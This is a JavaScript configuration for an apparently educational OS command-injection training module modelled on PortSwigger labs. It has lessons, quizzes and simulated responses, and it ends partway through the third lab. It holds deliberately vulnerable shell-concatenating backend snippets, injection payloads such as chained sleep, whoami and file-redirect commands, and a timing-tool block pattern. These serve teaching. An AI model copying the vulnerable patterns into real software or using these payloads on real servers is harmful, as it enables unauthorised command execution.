/**
 * OS Command Injection Module Configuration
 * 5 progressive labs aligned with PortSwigger Web Security Academy,
 * pairing plain-English storytelling, ScenePlayer cockpit animations,
 * non-spoiler exploration probes, and stepped hints.
 */
import {
    ciLab1VisibleChainScene,
    ciLab2TimeDelayScene,
    ciLab3RedirectScene,
    ciLab4OutOfBandDnsScene,
    ciLab5DnsExfilScene
} from '../../../assets/motion-graphics/ci-cockpit-scenes.js?v=20261204a';

export const moduleMetadata = {
    slug: 'command-injection',
    name: 'OS Command Injection',
    tagline: 'Understanding how user text reaches a server shell and how commands run—both visibly and silently',
    category: 'Server-Side Vulnerabilities',
    difficulty: 'PRACTITIONER',
    labCount: 5,
    wsaTopicUrl: 'https://portswigger.net/web-security/os-command-injection',
    commonMission: {
        title: 'Common Mission Objective',
        badge: 'ALL LABS',
        description: 'Break out of an application command and prove OS command execution—from visible output to blind timing, file drops, and DNS:',
        targetPath: 'whoami → peter-lab',
        targetLabel: 'OS USER / EXECUTION'
    }
};

export const fundamentals = {
    title: 'How Server Shells Work',
    subtitle: 'Core ideas from the Background page',
    pillars: [
        {
            number: '01',
            title: 'One String Into /bin/sh',
            color: 'text-sky-400',
            description: 'When server code builds a shell command by gluing text together (<code>/bin/sh -c "..."</code>), punctuation like <code>;</code>, <code>|</code>, <code>||</code>, or <code>&amp;</code> can end the first command and start a second one.'
        },
        {
            number: '02',
            title: 'The Too-Literal Assistant',
            color: 'text-emerald-400',
            description: 'Think of handing a clerk a slip that says: "Check shelf 1; also write down today\'s date." A shell reads every connecting symbol in the line instead of treating your box as plain data.'
        },
        {
            number: '03',
            title: 'Visible vs. Silent Channels',
            color: 'text-amber-400',
            description: 'Sometimes command output appears on the page. When stdout goes to <code>/dev/null</code> or runs in a background queue, you use timing pauses, redirected files, or external DNS lookups to see what ran.'
        }
    ]
};

// =====================================================================
// Shared simulation helpers for Labs 2–5 (feedback mail endpoints)
// =====================================================================

function analyzeFeedbackChain(rawInput) {
    const cleanInput = String(rawInput || '').trim();
    const match = cleanInput.match(/^(.*?)\s*(\|\||&&|;|\||&|\n)\s*([\s\S]*)$/);

    if (!match) {
        return {
            hasOperator: false,
            operator: null,
            emailPart: cleanInput,
            injectedCmd: '',
            trailingOp: ''
        };
    }

    const emailPart = match[1].trim();
    const operator = match[2];
    let rest = match[3].trim();
    let trailingOp = '';

    const tailMatch = rest.match(/^(.*?)\s*(\|\||&&|;|\||&|#)\s*$/);
    if (tailMatch) {
        rest = tailMatch[1].trim();
        trailingOp = tailMatch[2];
    }

    return {
        hasOperator: true,
        operator,
        emailPart,
        injectedCmd: rest,
        trailingOp
    };
}

function isSimpleValidEmail(emailPart) {
    return /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(emailPart);
}

function buildAndAbortedResult(joinedPath, emailPart, cmd, activeLines) {
    const emailOk = isSimpleValidEmail(emailPart);
    return {
        steps: [
            { label: '1. Form Email Text', value: emailPart || '(empty)', highlight: false },
            { label: '2. Built Shell String', value: joinedPath, highlight: true },
            {
                label: '3. Why Command 2 Skipped',
                value: emailOk
                    ? 'In this environment, the mail tool returned exit code 1 (no mail relay) — && stops on failure'
                    : `"${emailPart || '(empty)'}" is not an email, so mail failed (exit 1) and && aborted "${cmd}"`,
                status: 'blocked'
            }
        ],
        filterSummary: 'CHAIN ABORTED (&&)',
        joinedPath,
        output: 'HTTP 200 OK\nThank you for your feedback!\n\n[stdout/stderr redirected to /dev/null]',
        activeLines,
        isTarget: false,
        blocked: false,
        statusCode: '200 OK',
        latencyMs: 14,
        companionMood: 'blocked',
        companionMessage: `Look closely at the exit code! The first mail command failed (exit 1), and "&&" only runs the second command when the first SUCCEEDS (exit 0). Which separator runs command 2 even when command 1 fails?`
    };
}

export const labs = [
    // =========================================================================
    // LAB 01: Simple Case (Visible Stdout)
    // =========================================================================
    {
        id: 'lab-1',
        number: '01',
        level: 'APPRENTICE',
        title: 'OS command injection, simple case',
        wsaUrl: 'https://portswigger.net/web-security/os-command-injection/lab-simple',
        httpMethod: 'POST',
        endpointPrefix: '/product/stock?productId=1&storeId=',
        filterBadge: 'VISIBLE STDOUT',
        telemetryMode: 'process-spawn',
        roadmapBadge: 'VISIBLE OUTPUT',
        backendFile: 'stock_service.py',
        storyChapter: 'Chapter 1: Direct Concatenation',
        storyTitle: 'Zero Checks: User Text Into /bin/sh',
        objective: 'Find out which Linux user account runs the stock checker by breaking out of the storeId parameter.',
        sandboxGoal: 'Determine the current OS user',
        storyBridge: 'An online shop checks warehouse stock by passing productId and storeId straight into a shell command string. Whatever text the tool prints comes directly back inside the HTTP response. Watch the animation below, run a harmless probe to watch the shell split, and then reveal the current user.',
        defenderReaction: 'Dev Note: "storeId is only meant to hold a warehouse number like 1 or 2—why build an argument array?"',
        companionDialogue: {
            briefing: 'The server glues your storeId right onto stockreport.sh inside /bin/sh -c. Try the "1 ; date" probe to see a second command execute visibly, then figure out how to reveal the current OS user!',
            solved: 'Nice work! The shell ran both stockreport.sh and whoami, returning "peter-lab" straight on the page. Head down to the 2-question check.',
            blocked: 'Notice what happened: typing a command without a separator just passes it as storeId data. Place a separator after a valid store number like 1.'
        },
        vulnerabilitySummary: 'The app uses os.popen() to hand one joined string directly to /bin/sh, with zero checks on storeId.',
        labAnalogy: 'Writing "Check aisle 1; tell me your employee name" on a paper slip handed to a worker who obeys every sentence on the note.',
        bullets: [
            'The server concatenates <code>productId</code> and <code>storeId</code> directly into a <code>/bin/sh -c</code> string.',
            'Because stdout is returned in the HTTP body, anything an extra command prints shows up immediately.',
            'Separating <code>1</code> from a new command with <code>;</code>, <code>|</code>, <code>||</code>, or <code>&amp;</code> makes the shell run both.'
        ],
        scene: ciLab1VisibleChainScene,
        sceneCue: 'how adding ";" inside storeId causes /bin/sh to split the line into two commands and print both answers.',
        hints: [
            'Click the "1 ; date" probe first and check the Process Tree panel: two commands run under /bin/sh -c.',
            'Notice what happened when you sent "whoami" alone vs. "1 ; date": you need a number and a shell separator (like ; or |) first.',
            'Replace "date" with the short Linux command that prints the current user account.'
        ],
        hint: 'Place a shell separator like ";" or "|" after store ID 1, followed by the command that prints the current Linux user.',
        probes: [
            { label: '1', value: '1' },
            { label: 'whoami', value: 'whoami' },
            { label: '1 ; date', value: '1 ; date' },
            { label: '1 |', value: '1 |' }
        ],
        codeLines: [
            { num: 1, code: 'def check_stock(request):', active: true },
            { num: 2, code: '    pid = request.form.get("productId", "1")', active: true },
            { num: 3, code: '    sid = request.form.get("storeId", "1")', active: true },
            { num: 4, code: '    # Glues user text straight into a shell string', active: false, comment: true },
            { num: 5, code: '    cmd = f"stockreport.sh {pid} {sid}"', active: true },
            { num: 6, code: '    output = os.popen(cmd).read()', active: true },
            { num: 7, code: '    return Response(output, mimetype="text/plain")', active: true }
        ],
        simulate: (rawInput) => {
            const clean = String(rawInput || '').trim();
            const joined = `stockreport.sh 1 ${clean}`;
            const splitMatch = clean.match(/^(.*?)\s*(;|\|\||&&|\||&|\n)\s*([\s\S]*)$/);

            if (!splitMatch) {
                const isDefaultNum = /^[0-9]+$/.test(clean);
                return {
                    steps: [
                        { label: '1. storeId Value', value: clean || '(empty)', highlight: false },
                        { label: '2. Built Shell String', value: joined, highlight: true },
                        { label: '3. Shell Parsing', value: 'No operator found — passed as single storeId argument', status: 'blocked' }
                    ],
                    filterSummary: 'SINGLE COMMAND ONLY',
                    joinedPath: joined,
                    output: isDefaultNum
                        ? `382 units in stock at Store #${clean}`
                        : `stockreport.sh: invalid store ID "${clean || '(empty)'}"\n(Tip: try separating commands with ; or | after "1")`,
                    activeLines: [1, 2, 3, 5, 6, 7],
                    isTarget: false,
                    blocked: false,
                    statusCode: '200 OK',
                    companionMood: clean.toLowerCase() === 'whoami' ? 'blocked' : 'briefing',
                    companionMessage: clean.toLowerCase() === 'whoami'
                        ? 'Without a shell separator before it, /bin/sh simply handed "whoami" as a store number to stockreport.sh! Put "1" and a separator like ";" or "|" in front.'
                        : 'That ran stockreport.sh normally. Try the "1 ; date" probe to see how a separator launches a second command!'
                };
            }

            const leftArg = splitMatch[1].trim();
            const op = splitMatch[2];
            const secondCmd = splitMatch[3].trim();

            if (!secondCmd) {
                return {
                    steps: [
                        { label: '1. storeId Value', value: clean, highlight: false },
                        { label: '2. Built Shell String', value: joined, highlight: true },
                        { label: '3. Syntax Status', value: `Operator "${op}" found, waiting for a command after it`, status: 'blocked' }
                    ],
                    filterSummary: 'INCOMPLETE CHAIN',
                    joinedPath: joined,
                    output: `/bin/sh: syntax error: unexpected end of file after "${op}"`,
                    activeLines: [1, 2, 3, 5, 6, 7],
                    isTarget: false,
                    blocked: false,
                    statusCode: '500 Internal Server Error',
                    companionMood: 'blocked',
                    companionMessage: `Good start using "${op}"! Now type the command to run right after "${op}" (for example a command to reveal the OS user).`
                };
            }

            const lowerCmd = secondCmd.toLowerCase();
            const primaryOut = /^[0-9]+$/.test(leftArg) ? `382 units in stock at Store #${leftArg}\n` : '';

            if (op === '&&' && !/^[0-9]+$/.test(leftArg)) {
                return {
                    steps: [
                        { label: '1. storeId Value', value: clean, highlight: false },
                        { label: '2. Built Shell String', value: joined, highlight: true },
                        { label: '3. Chain Aborted', value: `stockreport.sh failed on "${leftArg || '(empty)'}", so && skipped "${secondCmd}"`, status: 'blocked' }
                    ],
                    filterSummary: 'ABORTED BY &&',
                    joinedPath: joined,
                    output: `stockreport.sh: invalid store ID "${leftArg || '(empty)'}"`,
                    activeLines: [1, 2, 3, 5, 6, 7],
                    isTarget: false,
                    blocked: false,
                    statusCode: '200 OK',
                    companionMood: 'blocked',
                    companionMessage: 'stockreport.sh needed a valid number before "&&", or use ";" / "|" / "||" instead.'
                };
            }

            if (/^whoami\b/.test(lowerCmd)) {
                return {
                    steps: [
                        { label: '1. storeId Value', value: clean, highlight: false },
                        { label: '2. Operator Parsed', value: `Split at "${op}" → command #2: "${secondCmd}"`, highlight: true },
                        { label: '3. Returned Output', value: 'Stdout captured and sent back in HTTP 200: peter-lab', isTarget: true }
                    ],
                    filterSummary: 'VISIBLE EXECUTION',
                    joinedPath: joined,
                    output: `${op === '|' ? '' : primaryOut}peter-lab`,
                    activeLines: [1, 2, 3, 5, 6, 7],
                    isTarget: true,
                    blocked: false,
                    statusCode: '200 OK',
                    companionMood: 'solved',
                    companionMessage: 'Awesome! Both commands ran inside /bin/sh, and whoami printed "peter-lab" directly in the HTTP response!'
                };
            }

            const demoOutputs = {
                date: 'Wed Dec 02 09:12:44 UTC 2026',
                pwd: '/var/www/shop',
                id: 'uid=1001(peter-lab) gid=1001(peter-lab) groups=1001(peter-lab)',
                uname: 'Linux',
                'uname -a': 'Linux shop-prod 6.1.0-x86_64 GNU/Linux',
                ls: 'app.py  stockreport.sh  templates/'
            };
            const matchedKey = Object.keys(demoOutputs).find(k => lowerCmd === k || lowerCmd.startsWith(k + ' '));
            const cmdResult = matchedKey ? demoOutputs[matchedKey] : `Executed: ${secondCmd} (command succeeded)`;

            return {
                steps: [
                    { label: '1. storeId Value', value: clean, highlight: false },
                    { label: '2. Operator Parsed', value: `Split at "${op}" → running "${secondCmd}"`, highlight: true },
                    { label: '3. Result', value: 'Second command printed output on the page — now reveal the Linux username', highlight: false }
                ],
                filterSummary: 'CHAINED COMMAND RAN',
                joinedPath: joined,
                output: `${op === '|' ? '' : primaryOut}${cmdResult}`,
                activeLines: [1, 2, 3, 5, 6, 7],
                isTarget: false,
                blocked: false,
                statusCode: '200 OK',
                companionMood: 'briefing',
                companionMessage: `That ran "${secondCmd}" and printed its output cleanly! Now swap "${secondCmd}" for the command that checks the current Linux username.`
            };
        },
        quizPool: [
            {
                question: 'Why did sending "1 ; date" run date even though the app only asked for storeId?',
                options: [
                    'Because ";" tells /bin/sh to finish the first command and start a second command',
                    'Because storeId always evaluates mathematical equations',
                    'Because os.popen() sends HTTP POST keys to a SQL database'
                ],
                correctIndex: 0,
                explanation: 'The app pasted storeId straight into a /bin/sh command string, so ";" acted as a command separator.'
            },
            {
                question: 'Why did sending "whoami" without "1 ;" or "|" fail to reveal the OS user?',
                options: [
                    'whoami only works in GET requests',
                    'stockreport.sh received "whoami" as its storeId argument instead of /bin/sh treating it as a new command',
                    'Python blocked the word whoami'
                ],
                correctIndex: 1,
                explanation: 'Without a shell operator separating it, "whoami" stayed in the storeId argument slot of stockreport.sh.'
            },
            {
                question: 'Which coding change prevents user text from starting extra shell commands?',
                options: [
                    'Renaming the HTML form parameter from storeId to warehouse',
                    'Passing an argument array directly to subprocess.run(..., shell=False) so no shell parses punctuation',
                    'Adding a comment line above os.popen()'
                ],
                correctIndex: 1,
                explanation: 'Bypassing the shell with an argument list (shell=False) guarantees user text stays plain data.'
            },
            {
                question: 'In Lab 01, why could you read the output of your extra command immediately in the browser?',
                options: [
                    'The server saved every terminal command into a cookie',
                    'The code read os.popen(...).read() and returned stdout directly in the HTTP response body',
                    'The browser has direct access to the server disk'
                ],
                correctIndex: 1,
                explanation: 'Because the backend captured stdout and returned it in the HTTP response, any printed command output appeared visibly.'
            }
        ]
    },

    // =========================================================================
    // LAB 02: Blind Time Delays
    // =========================================================================
    {
        id: 'lab-2',
        number: '02',
        level: 'PRACTITIONER',
        title: 'Blind OS command injection with time delays',
        wsaUrl: 'https://portswigger.net/web-security/os-command-injection/lab-blind-time-delays',
        httpMethod: 'POST',
        endpointPrefix: '/feedback/submit?email=',
        filterBadge: 'STDOUT → /dev/null',
        telemetryMode: 'time-delay',
        roadmapBadge: 'SILENT / TIMING',
        backendFile: 'feedback_mailer.js',
        storyChapter: 'Chapter 2: Flying Blind',
        storyTitle: 'Muted Output: Listening With a Stopwatch',
        objective: 'Prove OS commands still run on the feedback form by causing a 10-second delay in the server response.',
        sandboxGoal: 'Trigger a 10-second time delay',
        storyBridge: 'Seeing what happened in Lab 1, the developers moved to a feedback mailer that sends all stdout and stderr into /dev/null and always replies with the exact same "Thank you!" page. Commands still run inside sh -c, though—watch the animation and use timing probes to hear the server pause.',
        defenderReaction: 'Dev Note: "We muted stdout with >/dev/null 2>&1 and return fixed text. Nobody can see anything!"',
        companionDialogue: {
            briefing: 'Everything printed by commands goes straight to /dev/null, so "whoami" prints nothing! Compare "x && sleep 3 &&" vs "x || sleep 3 ||" first to watch how exit codes affect the Response Stopwatch.',
            solved: 'Boom! The response clock jumped to 10,024 ms—proving arbitrary commands ran even with zero printed output.',
            blocked: 'Still instant? Check your separator and whether you asked for a full 10-second wait (e.g., ping -c 10 127.0.0.1 or sleep 10).'
        },
        vulnerabilitySummary: 'exec() passes a concatenated mail command to sh -c while throwing stdout/stderr into /dev/null. Because the HTTP server waits for the shell to finish, timing commands visibly delay the response.',
        labAnalogy: 'Knocking on a soundproof room door and asking someone inside to count to ten before handing back a blank card—you never hear them speak, yet the wait proves they heard you.',
        bullets: [
            'The server sends <code>&gt;/dev/null 2&gt;&amp;1</code>, hiding all text output—even if <code>whoami</code> runs.',
            'Passing fake email text (<code>x</code>) makes <code>mail</code> exit with code <code>1</code>, so <code>&amp;&amp;</code> aborts whereas <code>||</code>, <code>;</code>, and <code>|</code> run your next command.',
            'Use a command like <code>ping -c 10 127.0.0.1</code> or <code>sleep 10</code> (followed by a trailing separator or comment) to create a clean 10-second pause.'
        ],
        scene: ciLab2TimeDelayScene,
        sceneCue: 'why "x || sleep 3 ||" causes a visible 3-second jump on the browser response clock even though stdout disappears.',
        hints: [
            'Run the "x ; whoami ;" and "x || sleep 3 ||" probes back-to-back. Notice whoami prints nothing, while sleep 3 jumps the timer to ~3,000 ms!',
            'If you tried "&&" with a fake email like "x", remember "mail" exits 1 (failed), so "&&" skips command 2. Use "||", ";", "|", or "&" instead.',
            'Ask the shell to pause for 10 seconds (ping -c 10 127.0.0.1 or sleep 10) inside your separator pair.'
        ],
        hint: 'Use a separator that runs on failure (like "||" or ";") and run "ping -c 10 127.0.0.1" or "sleep 10" between separators.',
        probes: [
            { label: 'user@example.com', value: 'user@example.com' },
            { label: 'x && sleep 3 &&', value: 'x && sleep 3 &&' },
            { label: 'x || sleep 3 ||', value: 'x || sleep 3 ||' },
            { label: 'x ; whoami ;', value: 'x ; whoami ;' }
        ],
        codeLines: [
            { num: 1, code: 'app.post("/feedback/submit", (req, res) => {', active: true },
            { num: 2, code: '    const email = req.body.email || "";', active: true },
            { num: 3, code: '    // Output muted to /dev/null, but Node still waits for sh -c to exit', active: false, comment: true },
            { num: 4, code: '    const cmd = `mail -s "Feedback" ${email} >/dev/null 2>&1`;', active: true },
            { num: 5, code: '    exec(cmd, () => res.send("Thank you for your feedback!"));', active: true },
            { num: 6, code: '});', active: true }
        ],
        simulate: (rawInput) => {
            const parsed = analyzeFeedbackChain(rawInput);
            const clean = String(rawInput || '').trim();
            const joined = `mail -s "Feedback" ${clean} >/dev/null 2>&1`;

            if (!parsed.hasOperator) {
                return {
                    steps: [
                        { label: '1. email Input', value: clean || '(empty)', highlight: false },
                        { label: '2. Built Shell Command', value: joined, highlight: true },
                        { label: '3. Response Behavior', value: 'Replied in 12 ms — all stdout muted to /dev/null', status: 'blocked' }
                    ],
                    filterSummary: 'NORMAL / BLIND (12 ms)',
                    joinedPath: joined,
                    output: 'HTTP 200 OK (12 ms)\nThank you for your feedback!',
                    activeLines: [1, 2, 4, 5, 6],
                    isTarget: false,
                    blocked: false,
                    statusCode: '200 OK',
                    latencyMs: 12,
                    companionMood: 'briefing',
                    companionMessage: 'Notice stdout is silent. Try "x || sleep 3 ||" to watch how a shell command delays the HTTP response stopwatch!'
                };
            }

            if (parsed.operator === '&&') {
                return buildAndAbortedResult(joined, parsed.emailPart, parsed.injectedCmd || '(empty)', [1, 2, 4, 5, 6]);
            }

            const cmd = parsed.injectedCmd.toLowerCase();
            if (!cmd) {
                return {
                    steps: [
                        { label: '1. Separator Detected', value: `"${parsed.operator}" found`, highlight: true },
                        { label: '2. Next Command', value: 'Missing command after separator', status: 'blocked' }
                    ],
                    filterSummary: 'INCOMPLETE CHAIN',
                    joinedPath: joined,
                    output: 'HTTP 500 Internal Server Error',
                    activeLines: [1, 2, 4, 5, 6],
                    isTarget: false,
                    blocked: false,
                    statusCode: '500 Internal Server Error',
                    latencyMs: 8,
                    companionMood: 'blocked',
                    companionMessage: `You placed "${parsed.operator}", now add a timing command (such as sleep 10 or ping -c 10 127.0.0.1) after it.`
                };
            }

            const sleepMatch = cmd.match(/^(?:\/bin\/)?sleep\s+(\d+)$/);
            const pingMatch = cmd.match(/^ping\s+(?:-[a-z]*c\s*(\d+)|127\.0\.0\.1\s+-c\s*(\d+))/);
            const pingShortMatch = cmd.match(/^ping\s+-c(\d+)\b/);
            const delaySec = sleepMatch
                ? parseInt(sleepMatch[1], 10)
                : pingMatch
                    ? parseInt(pingMatch[1] || pingMatch[2], 10)
                    : pingShortMatch
                        ? parseInt(pingShortMatch[1], 10)
                        : 0;

            if (delaySec >= 10) {
                const ms = delaySec * 1000 + 24;
                return {
                    steps: [
                        { label: '1. Chain Triggered', value: `Separator "${parsed.operator}" executed "${parsed.injectedCmd}"`, highlight: true },
                        { label: '2. Synchronous Wait', value: `Server blocked for ${delaySec}s before calling res.send()`, highlight: true },
                        { label: '3. Timing Channel', value: `Stopwatch hit ${ms.toLocaleString()} ms (>= 10,000 ms target)`, isTarget: true }
                    ],
                    filterSummary: `BLIND DELAY VERIFIED (${delaySec}s)`,
                    joinedPath: joined,
                    output: `HTTP 200 OK (${ms.toLocaleString()} ms)\nThank you for your feedback!\n\n[Execution confirmed via ${delaySec}-second response delay]`,
                    activeLines: [1, 2, 4, 5, 6],
                    isTarget: true,
                    blocked: false,
                    statusCode: '200 OK',
                    latencyMs: ms,
                    companionMood: 'solved',
                    companionMessage: `Spot on! Even though the page only says "Thank you!", the ${(ms / 1000).toFixed(1)}-second stall proves "${parsed.injectedCmd}" executed inside sh -c.`
                };
            }

            if (delaySec > 0) {
                const ms = delaySec * 1000 + 11;
                return {
                    steps: [
                        { label: '1. Chain Triggered', value: `Separator "${parsed.operator}" executed "${parsed.injectedCmd}"`, highlight: true },
                        { label: '2. Partial Delay', value: `Delayed ${ms.toLocaleString()} ms — target requires 10 seconds`, status: 'blocked' }
                    ],
                    filterSummary: `SHORT DELAY (${delaySec}s)`,
                    joinedPath: joined,
                    output: `HTTP 200 OK (${ms.toLocaleString()} ms)\nThank you for your feedback!`,
                    activeLines: [1, 2, 4, 5, 6],
                    isTarget: false,
                    blocked: false,
                    statusCode: '200 OK',
                    latencyMs: ms,
                    companionMood: 'briefing',
                    companionMessage: `The stopwatch jumped to ${(ms / 1000).toFixed(1)}s—your command definitely ran! Now scale that pause up to 10 seconds to clear the objective.`
                };
            }

            return {
                steps: [
                    { label: '1. Chain Triggered', value: `"${parsed.operator}" ran "${parsed.injectedCmd}"`, highlight: true },
                    { label: '2. Discarded Output', value: 'Finished fast; >/dev/null threw away any printed text', status: 'blocked' }
                ],
                filterSummary: 'RAN SILENTLY (15 ms)',
                joinedPath: joined,
                output: 'HTTP 200 OK (15 ms)\nThank you for your feedback!\n\n[Command finished immediately and stdout was discarded]',
                activeLines: [1, 2, 4, 5, 6],
                isTarget: false,
                blocked: false,
                statusCode: '200 OK',
                latencyMs: 15,
                companionMood: 'briefing',
                companionMessage: `"${parsed.injectedCmd}" ran behind the scenes, but /dev/null swallowed its text in 15 ms! Use a slow command like sleep 10 or ping -c 10 127.0.0.1 so you can measure it with time.`
            };
        },
        quizPool: [
            {
                question: 'Why does sending "x || sleep 10 ||" work when "x && sleep 10 &&" stays fast?',
                options: [
                    'Because "mail ... x" fails with a non-zero exit code, so && stops while || runs the fallback command',
                    'Because && turns off sleep on Linux',
                    'Because || runs commands twice as slow'
                ],
                correctIndex: 0,
                explanation: '"mail" rejects invalid input and exits 1; || executes command 2 on failure, whereas && only continues after exit code 0.'
            },
            {
                question: 'Why can you still detect command execution via time delays when >/dev/null discards stdout?',
                options: [
                    '/dev/null prints elapsed seconds at the bottom of HTML',
                    'The server waits synchronously for the whole shell command to exit before sending HTTP 200 OK',
                    'Time delays automatically create files inside /var/www/images/'
                ],
                correctIndex: 1,
                explanation: 'Because the web handler awaits shell completion before replying, any duration spent sleeping delays the HTTP response.'
            },
            {
                question: 'Why is "ping -c 10 127.0.0.1" common on PortSwigger labs when testing Linux delays?',
                options: [
                    'Linux ping sends 1 packet per second by default, so -c 10 sends 10 packets (~9–10 seconds wait) reliably',
                    'ping -c 10 shuts down the firewall',
                    '127.0.0.1 sends output back into the HTML title'
                ],
                correctIndex: 0,
                explanation: 'On Linux, ping spacing is 1 second per ICMP echo; "-c 10" produces a dependable ~10 second pause even if sleep is missing or differently named.'
            },
            {
                question: 'Why is a trailing separator or "#" (like "x || ping -c 10 127.0.0.1 ||") often helpful when injecting into the middle of a command string?',
                options: [
                    'It encrypts the HTTP POST body',
                    'It cleanly separates your command from whatever trailing arguments the server glues after the user field',
                    'It makes the response return HTTP 404'
                ],
                correctIndex: 1,
                explanation: 'If code appends extra flags or words after your parameter, a trailing separator (or # comment) prevents syntax errors from breaking your command.'
            }
        ]
    },

    // =========================================================================
    // LAB 03: Blind Output Redirection
    // =========================================================================
    {
        id: 'lab-3',
        number: '03',
        level: 'PRACTITIONER',
        title: 'Blind OS command injection with output redirection',
        wsaUrl: 'https://portswigger.net/web-security/os-command-injection/lab-blind-output-redirection',
        httpMethod: 'POST',
        endpointPrefix: '/feedback/submit?email=',
        filterBadge: 'REDIRECT >',
        telemetryMode: 'webroot-drop',
        roadmapBadge: 'FILE CAPTURE',
        backendFile: 'feedback_processor.php',
        storyChapter: 'Chapter 3: Capturing Silent Output',
        storyTitle: 'Timing Blocked — Redirect Stdout to a File',
        objective: 'Write the output of checking the current OS user into a readable file inside /var/www/images/.',
        sandboxGoal: 'Redirect whoami output into /var/www/images/',
        storyBridge: 'Now the security team blocked timing utilities like ping and sleep! Stdout is still thrown into /dev/null. Luckily, the app serves images out of a writable folder at /var/www/images/. Instead of printing to /dev/null, can you redirect command output into a file there before it gets discarded?',
        defenderReaction: 'Dev Note: "We blocked ping and sleep so nobody can measure delays, and feedback stdout stays hidden."',
        companionDialogue: {
            briefing: 'Time commands are blocked (HTTP 403), and stdout still goes nowhere! Try the "x || date > /var/www/images/note.txt ||" probe to watch how ">" saves output into /var/www/images/, then capture the current OS user instead.',
            solved: 'Clever! You redirected stdout straight into /var/www/images/ before /dev/null touched it—revealing "peter-redir" via GET!',
            blocked: 'Check what happened: if timing tools were blocked (403) or output went to /dev/null, redirect a user-check command into /var/www/images/<filename>.txt using ">".'
        },
        vulnerabilitySummary: 'Although timing utilities are filtered and stdout is discarded, shell redirection (>) lets an injected command write its own stdout to any writable folder like /var/www/images/ before the outer command ends.',
        labAnalogy: 'A clerk tears up every report handed back to the desk, so you ask an assistant inside the office to slip a copy onto the public brochure shelf instead.',
        bullets: [
            '<code>ping</code> and <code>sleep</code> are blocked with HTTP 403, so timing side-channels are closed here.',
            'Redirecting with <code>&gt; /var/www/images/name.txt</code> captures the second command\'s stdout directly into a file.',
            'Because <code>/var/www/images/</code> is served by the website, any file written there can be fetched afterward.'
        ],
        scene: ciLab3RedirectScene,
        sceneCue: 'how ">" captures command output into /var/www/images/note.txt so /image?filename=note.txt can read it.',
        hints: [
            'Try "x || sleep 5 ||" and "x || date > /var/www/images/note.txt ||" to contrast what gets blocked vs. what lands on the File Drop Monitor.',
            'Notice ">" only redirects the command directly on its left side, saving stdout before the shell discards the mail command.',
            'Run the OS user command (whoami) and redirect its output with ">" into a file inside /var/www/images/ (for example /var/www/images/output.txt).'
        ],
        hint: 'Use a failing-chain separator ("||" or ";") and redirect "whoami > /var/www/images/output.txt" into the web images folder.',
        probes: [
            { label: 'user@example.com', value: 'user@example.com' },
            { label: 'x || sleep 5 ||', value: 'x || sleep 5 ||' },
            { label: 'x || whoami ||', value: 'x || whoami ||' },
            { label: 'x || date > /var/www/images/note.txt ||', value: 'x || date > /var/www/images/note.txt ||' }
        ],
        codeLines: [
            { num: 1, code: '$email = $_POST["email"] ?? "";', active: true },
            { num: 2, code: '// Blocks ping/sleep words, yet still passes string to shell_exec()', active: false, comment: true },
            { num: 3, code: 'if (preg_match("/\\b(ping|sleep|timeout)\\b/i", $email)) {', active: true },
            { num: 4, code: '    http_response_code(403); die("Blocked timing utility");', active: true },
            { num: 5, code: '}', active: true },
            { num: 6, code: '// Web folder /var/www/images/ is writable by www-data', active: false, comment: true },
            { num: 7, code: 'shell_exec("mail -s \'Feedback\' " . $email . " >/dev/null 2>&1");', active: true }
        ],
        simulate: (rawInput) => {
            const clean = String(rawInput || '').trim();
            const joined = `mail -s 'Feedback' ${clean} >/dev/null 2>&1`;

            if (/\b(ping|sleep|timeout|usleep)\b/i.test(clean)) {
                return {
                    steps: [
                        { label: '1. Filter Inspection', value: 'Matched timing utility pattern: ping / sleep / timeout', status: 'blocked' },
                        { label: '2. HTTP Status', value: '403 Forbidden — request rejected before shell_exec()', status: 'blocked' }
                    ],
                    filterSummary: 'BLOCKED (TIMING GUARD)',
                    joinedPath: joined,
                    output: 'HTTP 403 Forbidden\nBlocked timing utility detected in input.',
                    activeLines: [1, 3, 4, 5],
                    isTarget: false,
                    blocked: true,
                    blockReason: 'Timing tools (ping/sleep/timeout) are blocked with HTTP 403 in this lab.',
                    statusCode: '403 Forbidden',
                    companionMood: 'blocked',
                    companionMessage: 'The server blocked timing tools with 403! Instead of measuring delays, use ">" to redirect command output into a file inside /var/www/images/.'
                };
            }

            const parsed = analyzeFeedbackChain(clean);
            if (!parsed.hasOperator) {
                return {
                    steps: [
                        { label: '1. Filter Check', value: 'Passed timing guard (no ping/sleep)', status: 'bypassed' },
                        { label: '2. Shell Execution', value: 'No command separator — ran mail normally and muted stdout', status: 'blocked' }
                    ],
                    filterSummary: 'NO REDIRECT DETECTED',
                    joinedPath: joined,
                    output: 'HTTP 200 OK\nThank you for your feedback!',
                    activeLines: [1, 3, 7],
                    isTarget: false,
                    blocked: false,
                    statusCode: '200 OK',
                    companionMood: 'briefing',
                    companionMessage: 'Use a separator ("||" or ";") and ">" to save output into /var/www/images/ (try the date probe first to see it drop a file).'
                };
            }

            if (parsed.operator === '&&') {
                return buildAndAbortedResult(joined, parsed.emailPart, parsed.injectedCmd || '(empty)', [1, 3, 7]);
            }

            const cmd = parsed.injectedCmd;
            const redirMatch = cmd.match(/^(.+?)\s*>{1,2}\s*\/var\/www\/images\/([A-Za-z0-9._-]+)\s*$/);
            if (redirMatch) {
                const execPart = redirMatch[1].trim().toLowerCase();
                const filename = redirMatch[2];
                const isTargetUser = /^(?:whoami|id)\b/.test(execPart);
                const fileContents = /^whoami\b/.test(execPart)
                    ? 'peter-redir'
                    : /^id\b/.test(execPart)
                        ? 'uid=1002(peter-redir) gid=1002(peter-redir)'
                        : /^date\b/.test(execPart)
                            ? 'Wed Dec 02 09:15:02 UTC 2026'
                            : `Output captured from "${execPart}"`;

                if (isTargetUser) {
                    return {
                        steps: [
                            { label: '1. Chain Triggered', value: `Separator "${parsed.operator}" executed "${execPart}"`, highlight: true },
                            { label: '2. File Redirection (>)', value: `Wrote stdout to /var/www/images/${filename}`, highlight: true },
                            { label: '3. Retrieved File', value: `GET /image?filename=${filename} → "${fileContents}"`, isTarget: true }
                        ],
                        filterSummary: 'WEBROOT DROP CAPTURED',
                        joinedPath: joined,
                        output: `HTTP 200 OK\nThank you for your feedback!\n\n--- GET /image?filename=${filename} ---\n${fileContents}`,
                        activeLines: [1, 3, 7],
                        isTarget: true,
                        blocked: false,
                        statusCode: '200 OK',
                        droppedFile: `/var/www/images/${filename}`,
                        companionMood: 'solved',
                        companionMessage: `Brilliant! Writing whoami output to /var/www/images/${filename} saved "peter-redir" where the browser can read it!`
                    };
                }

                return {
                    steps: [
